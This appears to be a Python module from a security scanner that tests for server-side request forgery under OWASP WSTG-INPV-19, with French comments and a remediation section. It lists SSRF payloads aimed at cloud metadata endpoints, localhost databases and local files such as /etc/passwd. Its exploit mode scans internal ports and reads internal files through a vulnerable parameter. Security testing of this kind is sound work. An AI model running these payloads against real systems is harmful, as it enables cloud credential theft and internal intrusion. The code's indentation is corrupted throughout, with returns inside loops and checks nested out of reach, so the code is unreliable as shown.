# modules/inpv/inpv_19.py
"""
WSTG-INPV-19: Testing for Server Side Request Forgery (SSRF)
OWASP Web Security Testing Guide v4.2
Version: Production 1.0
"""

import re
import socket
from typing import List, Dict, Optional
import urllib.parse

from modules.base import BaseModule, Vulnerability, Severity
from utils.payload_loader import load_payloads
from core.exceptions import ModuleExecutionError

class WSTG_INPV_19(BaseModule):
    """
    Module de test pour les SSRF (Server Side Request Forgery)
    Détecte quand le serveur fait des requêtes vers des URLs contrôlées
    """

    def __init__(self, target: str, config: Dict):
        super().__init__(target, config)
        self.name = "Server Side Request Forgery (SSRF)"
        self.wstg_id = "WSTG-INPV-19"
        self.description = "Test for server-side request forgery vulnerabilities"

        # Payloads
        self.payloads = load_payloads('ssrf.txt')

        # URLs internes à tester
        self.internal_urls = [
        'http://127.0.0.1',
        'http://localhost',
        'http://169.254.169.254', # AWS metadata
        'http://metadata.google.internal', # GCP metadata
        'http://169.254.169.254/latest/meta-data/', # AWS
        'http://169.254.169.254/latest/user-data/',
        'http://127.0.0.1:8080',
        'http://127.0.0.1:3306',
        'http://127.0.0.1:5432',
        'http://127.0.0.1:6379',
        'http://127.0.0.1:9200', # Elasticsearch
        'http://127.0.0.1:5601', # Kibana
        'file:///etc/passwd',
        'gopher://localhost:8080',
        'dict://localhost:11211',
        'ftp://localhost:21'
        ]

        # Ports à scanner (si SSRF trouvé)
        self.ports_to_scan = [22, 80, 443, 3306, 5432, 6379, 8080, 9200, 5601, 11211]

    async def scan(self) -> List[Vulnerability]:
        """
        Mode scan - Détection des SSRF
        """
        self.logger.info(f" Scan SSRF sur {self.target}")

        try:
            # 1. Trouver les points d'entrée (URL fetch)
            entry_points = await self._find_entry_points()
            self.logger.info(f" {len(entry_points)} points d'entrée")

            # 2. Tester avec des URLs internes
            for point in entry_points:
                await self._test_ssrf(point)

            return self.vulnerabilities

        except Exception as e:
            self.logger.error(f"Erreur lors du scan: {e}")
            raise ModuleExecutionError(self.wstg_id, str(e))

    async def exploit(self) -> List[Vulnerability]:
        """
        Mode exploitation - Scan réseau interne et exfiltration
        """
        self.logger.info(f" Exploitation SSRF sur {self.target}")

        confirmed = []

        for vuln in self.vulnerabilities:
            # Scanner le réseau interne
            open_ports = await self._scan_internal_network(vuln)

            # Lire des fichiers
            files_read = await self._read_internal_files(vuln)

            if open_ports or files_read:
                vuln.confirmed = True
                vuln.severity = Severity.CRITICAL
                vuln.cvss = 9.0
                vuln.open_ports = open_ports
                vuln.files_read = files_read
                vuln.manual_check = self._get_manual_verification(vuln)
                confirmed.append(vuln)

                return confirmed

    async def _find_entry_points(self) -> List[Dict]:
        """
        Trouve les points d'entrée (URL fetch, download, etc.)
        """
        entry_points = []

        # Mots-clés indicateurs
        url_keywords = [
        'url', 'link', 'src', 'href', 'path', 'file',
        'download', 'fetch', 'get', 'read', 'load',
        'image', 'img', 'avatar', 'profile', 'document'
        ]

        # URLs avec paramètres
        if '?' in self.target:
            base, query = self.target.split('?', 1)
            params = query.split('&')

            for param in params:
                if '=' in param:
                    name, value = param.split('=', 1)
                    if any(keyword in name.lower() for keyword in url_keywords):
                        entry_points.append({
                        'url': base,
                        'method': 'GET',
                        'parameter': name,
                        'original_value': value,
                        'type': 'url'
                        })

                        # Crawler pour trouver d'autres paramètres
                        try:
                            response, status, headers = await self.http.get(self.target)
                            forms = self._extract_forms(response)

                            for form in forms:
                                for field in form['fields']:
                                    field_name = field['name'].lower()
                                    if any(keyword in field_name for keyword in url_keywords):
                                        entry_points.append({
                                        'url': form['action'],
                                        'method': form['method'],
                                        'parameter': field['name'],
                                        'type': 'form',
                                        'form_data': form
                                        })

                        except Exception as e:
                            self.logger.debug(f"Erreur crawling: {e}")

                            return entry_points

        return entry_points
    async def _test_ssrf(self, point: Dict):
        """
        Teste un point pour SSRF
        """
        url = point['url']
        param = point['parameter']
        method = point.get('method', 'GET')

        for test_url in self.internal_urls:
            try:
                encoded = urllib.parse.quote(test_url)

                if method.upper() == 'GET':
                    test_full_url = f"{url}?{param}={encoded}"
                    response, status, headers = await self.http.get(test_full_url)
                else:
                    data = {param: test_url}
                    response, status, headers = await self.http.post(url, data=data)

                    # Vérifier si on a accédé à une ressource interne
                    if self._is_ssrf_detected(response, test_url):
                        vuln = Vulnerability(
                        id=f"{self.wstg_id}-{len(self.vulnerabilities)+1}",
                        name="Server Side Request Forgery (SSRF)",
                        description=f"Parameter '{param}' can make requests to internal resources",
                        severity=Severity.HIGH,
                        cvss=8.0,
                        url=url,
                        parameter=param,
                        method=method,
                        test_url=test_url,
                        evidence=self._extract_evidence(response),
                        solution=self._get_solution(),
                        references=[
                        "https://owasp.org/www-community/attacks/Server_Side_Request_Forgery",
                        "https://portswigger.net/web-security/ssrf"
                        ]
                        )
                        self.vulnerabilities.append(vuln)
                        break

            except Exception as e:
                continue

    def _is_ssrf_detected(self, response: str, test_url: str) -> bool:
        """
        Vérifie si une requête interne a réussi
        """
        # Signatures AWS metadata
        if '169.254.169.254' in test_url:
            aws_signatures = ['instance-id', 'ami-id', 'public-keys', 'security-credentials']
            for sig in aws_signatures:
                if sig in response:
                    return True

                    # Signatures de fichiers
                    if 'file://' in test_url:
                        file_signatures = ['root:x:', '[fonts]', '<?php', 'DOCTYPE']
                        for sig in file_signatures:
                            if sig in response:
                                return True

                                # Signatures de bases de données
                                db_signatures = ['MySQL', 'PostgreSQL', 'Redis', 'Elasticsearch']
                                for sig in db_signatures:
                                    if sig in response:
                                        return True

                                        # Si la réponse n'est pas une erreur typique
                                        error_patterns = ['404', '403', 'Forbidden', 'Not Found']
                                        error_count = 0
                                        for pattern in error_patterns:
                                            if pattern in response:
                                                error_count += 1

                                                return error_count < 2 and len(response) > 100

    async def _scan_internal_network(self, vuln: Vulnerability) -> List[int]:
        """
        Scanne les ports internes via SSRF
        """
        url = vuln.url
        param = vuln.parameter
        method = vuln.method
        open_ports = []

        for port in self.ports_to_scan:
            test_url = f"http://127.0.0.1:{port}"

            try:
                encoded = urllib.parse.quote(test_url)

                if method.upper() == 'GET':
                    test_full_url = f"{url}?{param}={encoded}"
                    response, status, headers = await self.http.get(test_full_url)
                else:
                    response, status, headers = await self.http.post(url, data={param: test_url})

                    # Si pas d'erreur, le port est probablement ouvert
                    if len(response) > 50 and 'error' not in response.lower():
                        open_ports.append(port)

            except Exception as e:
                continue

            return open_ports

    async def _read_internal_files(self, vuln: Vulnerability) -> List[str]:
        """
        Tente de lire des fichiers internes
        """
        url = vuln.url
        param = vuln.parameter
        method = vuln.method
        files = []

        test_files = [
        'file:///etc/passwd',
        'file:///c:/windows/win.ini',
        'file:///var/www/html/config.php',
        'file:///etc/hosts'
        ]

        for test_file in test_files:
            try:
                encoded = urllib.parse.quote(test_file)

                if method.upper() == 'GET':
                    test_full_url = f"{url}?{param}={encoded}"
                    response, status, headers = await self.http.get(test_full_url)
                else:
                    response, status, headers = await self.http.post(url, data={param: test_file})

                    if len(response) > 100:
                        files.append(f"{test_file}: {response[:100]}...")

            except Exception as e:
                continue

            return files

    def _extract_forms(self, html: str) -> List[Dict]:
        """
        Extrait les formulaires du HTML
        """
        import re
        forms = []

        form_pattern = r'<form.*?</form>'
        input_pattern = r'<input.*?>'

        for form_html in re.findall(form_pattern, html, re.DOTALL | re.IGNORECASE):
            method_match = re.search(r'method=["\'](.*?)["\']', form_html, re.IGNORECASE)
            action_match = re.search(r'action=["\'](.*?)["\']', form_html, re.IGNORECASE)

            fields = []
            for input_html in re.findall(input_pattern, form_html, re.IGNORECASE):
                name_match = re.search(r'name=["\'](.*?)["\']', input_html, re.IGNORECASE)
                type_match = re.search(r'type=["\'](.*?)["\']', input_html, re.IGNORECASE)

                if name_match:
                    fields.append({
                    'name': name_match.group(1),
                    'type': type_match.group(1) if type_match else 'text'
                    })

                    forms.append({
                    'action': action_match.group(1) if action_match else self.target,
                    'method': method_match.group(1).upper() if method_match else 'GET',
                    'fields': fields
                    })

                    return forms

    def _extract_evidence(self, response: str) -> str:
        """
        Extrait une preuve de la vulnérabilité
        """
        # Chercher des signatures AWS
        if 'instance-id' in response:
            return "AWS Metadata accessed"
            if 'root:x:' in response:
                return "/etc/passwd accessed"
                return response[:200]

    def _get_manual_verification(self, vuln: Vulnerability) -> Dict:
        """
        Génère les instructions de vérification manuelle
        """
        return {
        'title': f"Vérification manuelle SSRF sur {vuln.parameter}",
        'steps': [
        f"1. Testez avec: {vuln.url}?{vuln.parameter}=http://127.0.0.1",
        "2. Puis: http://169.254.169.254/latest/meta-data/",
        "3. Puis: file:///etc/passwd",
        "4. Observez les réponses",
        "5. Si des données internes apparaissent, SSRF confirmé"
        ],
        'payloads': """
        # Localhost
        http://127.0.0.1
        http://localhost
        http://localhost:8080
        http://localhost:3306
        http://localhost:5432

        # Metadata cloud
        http://169.254.169.254/latest/meta-data/
        http://169.254.169.254/latest/user-data/
        http://metadata.google.internal/computeMetadata/v1/
        http://100.100.100.200/latest/meta-data/ # Alibaba

        # Fichiers
        file:///etc/passwd
        file:///c:/windows/win.ini
        file:///var/www/html/config.php

        # Protocoles
        gopher://localhost:8080
        dict://localhost:11211
        ftp://localhost:21
        """,
        'risk': "Accès à des ressources internes, scan réseau, exfiltration de données",
        'impact': "Compromission de services internes, vol de credentials cloud"
        }

    def _get_solution(self) -> str:
        """
        Retourne la solution pour corriger la vulnérabilité
        """
        return """
        Pour corriger les SSRF:

        1. Liste blanche des domaines autorisés:
        - N'autoriser que des domaines spécifiques
        - Bloquer les IP privées (127.0.0.0/8, 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16)

        2. Validation stricte:
        - Valider que l'URL commence par http:// ou https://
        - Interdire les autres protocoles (file://, gopher://, dict://)
        - Résoudre le nom de domaine et vérifier l'IP

        3. Filtres:
        - Bloquer les métadonnées cloud (169.254.169.254, metadata.google.internal)
        - Bloquer l'accès aux ports sensibles (3306, 5432, 6379)

        4. Authentification:
        - Nécessiter une authentification pour les requêtes internes
        - Token d'accès pour les métadonnées cloud

        5. WAF/Règles:
        - Bloquer les IP privées dans les URLs
        - Détecter les tentatives d'accès aux métadonnées
        """
